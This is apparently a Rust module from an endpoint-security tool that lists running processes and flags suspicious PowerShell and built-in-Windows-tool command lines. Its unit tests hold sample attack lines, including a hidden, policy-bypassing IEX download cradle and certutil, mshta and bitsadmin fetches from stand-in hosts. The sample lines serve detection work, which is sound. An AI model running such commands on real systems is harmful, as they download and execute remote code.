//! Suspicious process / PowerShell detection.
//!
//! Enumeration: `/proc` on Linux; on Windows, PowerShell
//! `Get-CimInstance Win32_Process | ConvertTo-Json` (parser fixture-tested),
//! with `tasklist /fo CSV` as a name-only fallback parser. Command lines of
//! elevated/other-user processes may be empty without elevation — the
//! classifier then simply sees less, it never invents a command line.
//!
//! Classification is a pure function over a command-line string.

use crate::tasks::parse_csv;
use crate::{signal, Result, Signal, TargetKind};
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProcessInfo {
    pub pid: u32,
    pub name: String,
    pub command_line: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ProcessFlag {
    /// powershell -enc / -EncodedCommand <base64>
    EncodedCommand,
    /// IEX / Invoke-Expression, especially with a download.
    InvokeExpression,
    /// DownloadString / DownloadFile / Invoke-WebRequest piped to execution.
    DownloadCradle,
    /// -WindowStyle Hidden / -w hidden
    HiddenWindow,
    /// -ExecutionPolicy Bypass / Unrestricted
    BypassExecutionPolicy,
    /// certutil -urlcache, bitsadmin /transfer, mshta http…, rundll32 javascript:
    LolbinDownload,
}

impl ProcessFlag {
    fn describe(self) -> (f64, f64, &'static str) {
        // (severity, confidence, evidence)
        match self {
            Self::EncodedCommand => (75.0, 0.8, "PowerShell is running an encoded (hidden) command, a common malware technique."),
            Self::InvokeExpression => (80.0, 0.8, "A command is executing code from a string (Invoke-Expression/IEX), often used to run downloaded malware."),
            Self::DownloadCradle => (85.0, 0.85, "A command is downloading code from the internet and running it (download cradle)."),
            Self::HiddenWindow => (55.0, 0.65, "PowerShell was started with a hidden window, so the user cannot see what it is doing."),
            Self::BypassExecutionPolicy => (60.0, 0.7, "PowerShell execution policy was bypassed, ignoring the script safety setting."),
            Self::LolbinDownload => (80.0, 0.8, "A built-in Windows tool is being used to download or run remote code (living-off-the-land technique)."),
        }
    }
}

fn has_token(haystack: &str, tokens: &[&str]) -> bool {
    // Token = preceded by start/space/quote/dash boundary handling is done by
    // callers including the dash where relevant; here require the following
    // char to not be alphanumeric so "-enc" doesn't match "-encoding".
    tokens.iter().any(|tok| {
        haystack.match_indices(tok).any(|(i, _)| {
            let after = haystack[i + tok.len()..].chars().next();
            !matches!(after, Some(c) if c.is_ascii_alphanumeric())
        })
    })
}

/// Classify one command line. Pure; heavily unit-tested.
pub fn classify_command_line(command_line: &str) -> Vec<ProcessFlag> {
    let cmd = command_line.to_lowercase();
    let is_powershell = cmd.contains("powershell") || cmd.contains("pwsh");
    let mut flags = Vec::new();

    if is_powershell {
        if has_token(&cmd, &["-enc", "-encodedcommand", "-e "])
            || cmd.contains("-encodedcommand")
        {
            flags.push(ProcessFlag::EncodedCommand);
        }
        if cmd.contains("-windowstyle hidden")
            || cmd.contains("-w hidden")
            || cmd.contains("-windowstyle:hidden")
            || cmd.contains("-w:hidden")
        {
            flags.push(ProcessFlag::HiddenWindow);
        }
        if (cmd.contains("-executionpolicy") || cmd.contains("-ep ") || cmd.contains("-ex "))
            && (cmd.contains("bypass") || cmd.contains("unrestricted"))
        {
            flags.push(ProcessFlag::BypassExecutionPolicy);
        }
    }

    let downloads = cmd.contains("downloadstring")
        || cmd.contains("downloadfile")
        || cmd.contains("downloaddata")
        || cmd.contains("invoke-webrequest")
        || cmd.contains("invoke-restmethod")
        || has_token(&cmd, &["iwr", "irm", "curl", "wget"])
            && (cmd.contains("http://") || cmd.contains("https://"));
    let executes = cmd.contains("invoke-expression")
        || has_token(&cmd, &["iex"])
        || cmd.contains("| iex")
        || cmd.contains("invoke-command");

    if cmd.contains("invoke-expression") || has_token(&cmd, &["iex"]) {
        flags.push(ProcessFlag::InvokeExpression);
    }
    if downloads && (executes || is_powershell) {
        flags.push(ProcessFlag::DownloadCradle);
    }

    if (cmd.contains("certutil") && (cmd.contains("-urlcache") || cmd.contains("-decode")))
        || (cmd.contains("bitsadmin") && cmd.contains("/transfer"))
        || (cmd.contains("mshta") && (cmd.contains("http") || cmd.contains("javascript:")))
        || (cmd.contains("rundll32") && cmd.contains("javascript:"))
        || (cmd.contains("regsvr32") && cmd.contains("/i:http"))
    {
        flags.push(ProcessFlag::LolbinDownload);
    }
    flags
}

/// Signals for every flagged process. Evidence names the process and flag;
/// the raw command line is kept in `target` only as `name (pid N)` so
/// personal paths/arguments are not copied into reports.
pub fn scan_processes(processes: &[ProcessInfo]) -> Vec<Signal> {
    let mut out = Vec::new();
    for p in processes {
        if p.command_line.is_empty() {
            continue;
        }
        for flag in classify_command_line(&p.command_line) {
            let (severity, confidence, evidence) = flag.describe();
            out.push(signal(
                &format!("suspicious_process_{}", serde_json::to_string(&flag).unwrap_or_default().trim_matches('"')),
                severity,
                confidence,
                format!("{} (process {}, PID {})", evidence, p.name, p.pid),
                Some(format!("{} (pid {})", p.name, p.pid)),
                Some(TargetKind::File),
            ));
        }
    }
    out
}

/// Parse `Get-CimInstance Win32_Process | Select ProcessId,Name,CommandLine
/// | ConvertTo-Json -Compress` output (object or array). Fixture-tested.
pub fn parse_cim_process_json(input: &str) -> Vec<ProcessInfo> {
    #[derive(Deserialize)]
    struct Raw {
        #[serde(rename = "ProcessId")]
        pid: u32,
        #[serde(rename = "Name")]
        name: String,
        #[serde(rename = "CommandLine", default)]
        command_line: Option<String>,
    }
    let trimmed = input.trim();
    let raws: Vec<Raw> = serde_json::from_str(trimmed)
        .or_else(|_| serde_json::from_str::<Raw>(trimmed).map(|r| vec![r]))
        .unwrap_or_default();
    raws.into_iter()
        .map(|r| ProcessInfo {
            pid: r.pid,
            name: r.name,
            command_line: r.command_line.unwrap_or_default(),
        })
        .collect()
}

/// Parse `tasklist /fo CSV` output (name + pid only; no command lines —
/// that limitation is exactly why CIM is preferred on Windows).
pub fn parse_tasklist_csv(input: &str) -> Vec<ProcessInfo> {
    parse_csv(input)
        .into_iter()
        .skip(1)
        .filter_map(|r| {
            let name = r.first()?.trim().to_string();
            let pid: u32 = r.get(1)?.trim().parse().ok()?;
            Some(ProcessInfo { pid, name, command_line: String::new() })
        })
        .collect()
}

/// List running processes on this platform.
pub fn list_processes() -> Result<Vec<ProcessInfo>> {
    #[cfg(target_os = "linux")]
    {
        Ok(list_processes_proc())
    }
    #[cfg(windows)]
    {
        let output = std::process::Command::new("powershell.exe")
            .args([
                "-NoProfile",
                "-NonInteractive",
                "-Command",
                "Get-CimInstance Win32_Process | Select-Object ProcessId,Name,CommandLine | ConvertTo-Json -Compress",
            ])
            .output()?;
        let procs = parse_cim_process_json(&String::from_utf8_lossy(&output.stdout));
        if !procs.is_empty() {
            return Ok(procs);
        }
        // Fallback: names only.
        let output = std::process::Command::new("tasklist")
            .args(["/fo", "CSV"])
            .output()?;
        Ok(parse_tasklist_csv(&String::from_utf8_lossy(&output.stdout)))
    }
    #[cfg(not(any(target_os = "linux", windows)))]
    {
        Err(crate::RealtimeError::Unsupported(
            "process enumeration is implemented for Windows and Linux only".into(),
        ))
    }
}

#[cfg(target_os = "linux")]
fn list_processes_proc() -> Vec<ProcessInfo> {
    let mut out = Vec::new();
    let Ok(entries) = std::fs::read_dir("/proc") else {
        return out;
    };
    for e in entries.flatten() {
        let name = e.file_name().to_string_lossy().to_string();
        let Ok(pid) = name.parse::<u32>() else { continue };
        let base = e.path();
        let comm = std::fs::read_to_string(base.join("comm"))
            .map(|s| s.trim().to_string())
            .unwrap_or_default();
        let command_line = std::fs::read(base.join("cmdline"))
            .map(|bytes| {
                bytes
                    .split(|&b| b == 0)
                    .filter(|part| !part.is_empty())
                    .map(|part| String::from_utf8_lossy(part).to_string())
                    .collect::<Vec<_>>()
                    .join(" ")
            })
            .unwrap_or_default();
        out.push(ProcessInfo {
            pid,
            name: if comm.is_empty() { name } else { comm },
            command_line,
        });
    }
    out.sort_by_key(|p| p.pid);
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flags_classic_powershell_attack() {
        let flags = classify_command_line(
            "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand aQBmACAAKABpAHcAcgAgAGgAdAB0AHAAKQA=",
        );
        assert!(flags.contains(&ProcessFlag::EncodedCommand));
        assert!(flags.contains(&ProcessFlag::HiddenWindow));
        assert!(flags.contains(&ProcessFlag::BypassExecutionPolicy));
    }

    #[test]
    fn flags_download_cradle_and_iex() {
        let flags = classify_command_line(
            "powershell -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('https://evil.example/a.ps1')\"",
        );
        assert!(flags.contains(&ProcessFlag::InvokeExpression));
        assert!(flags.contains(&ProcessFlag::DownloadCradle));
        assert!(flags.contains(&ProcessFlag::HiddenWindow));
        assert!(flags.contains(&ProcessFlag::BypassExecutionPolicy));
    }

    #[test]
    fn flags_lolbins() {
        assert!(classify_command_line("certutil.exe -urlcache -split -f https://x/y.exe y.exe")
            .contains(&ProcessFlag::LolbinDownload));
        assert!(classify_command_line("mshta https://evil.example/x.hta")
            .contains(&ProcessFlag::LolbinDownload));
        assert!(classify_command_line("bitsadmin /transfer job https://x/y C:\\y")
            .contains(&ProcessFlag::LolbinDownload));
    }

    #[test]
    fn benign_commands_are_quiet() {
        for cmd in [
            "powershell.exe -File C:\\Scripts\\backup.ps1",
            "notepad.exe C:\\Users\\me\\notes.txt",
            "chrome.exe --type=renderer",
            "git clone https://github.com/example/repo.git",
            "python3 manage.py runserver",
            // '-enc' substring inside another word must not fire.
            "myencoder.exe -encoding utf8 file.wav",
        ] {
            assert!(classify_command_line(cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn parses_cim_json_array_and_single() {
        let array = r#"[{"ProcessId":4,"Name":"System","CommandLine":null},{"ProcessId":1234,"Name":"powershell.exe","CommandLine":"powershell -enc AAAA"}]"#;
        let procs = parse_cim_process_json(array);
        assert_eq!(procs.len(), 2);
        assert_eq!(procs[0].command_line, "");
        assert_eq!(procs[1].pid, 1234);
        let single = r#"{"ProcessId":7,"Name":"cmd.exe","CommandLine":"cmd /c dir"}"#;
        assert_eq!(parse_cim_process_json(single).len(), 1);
        assert!(parse_cim_process_json("garbage").is_empty());
    }

    #[test]
    fn parses_tasklist_csv() {
        let csv = "\"Image Name\",\"PID\",\"Session Name\",\"Session#\",\"Mem Usage\"\r\n\"System Idle Process\",\"0\",\"Services\",\"0\",\"8 K\"\r\n\"powershell.exe\",\"4321\",\"Console\",\"1\",\"80,000 K\"\r\n";
        let procs = parse_tasklist_csv(csv);
        assert_eq!(procs.len(), 2);
        assert_eq!(procs[1].name, "powershell.exe");
        assert_eq!(procs[1].pid, 4321);
    }

    #[test]
    fn scan_processes_emits_brain_signals() {
        let procs = vec![
            ProcessInfo { pid: 1, name: "notepad.exe".into(), command_line: "notepad a.txt".into() },
            ProcessInfo {
                pid: 2,
                name: "powershell.exe".into(),
                command_line: "powershell -w hidden -enc AAAA".into(),
            },
        ];
        let signals = scan_processes(&procs);
        assert_eq!(signals.len(), 2);
        assert!(signals.iter().all(|s| s.agent == crate::AgentId::Realtime));
        assert!(crate::evaluate_risk(signals).score >= 30);
    }

    #[test]
    #[cfg(target_os = "linux")]
    fn lists_real_proc_processes() {
        let procs = list_processes().unwrap();
        assert!(!procs.is_empty());
        assert!(procs.iter().any(|p| p.pid == std::process::id()));
    }
}
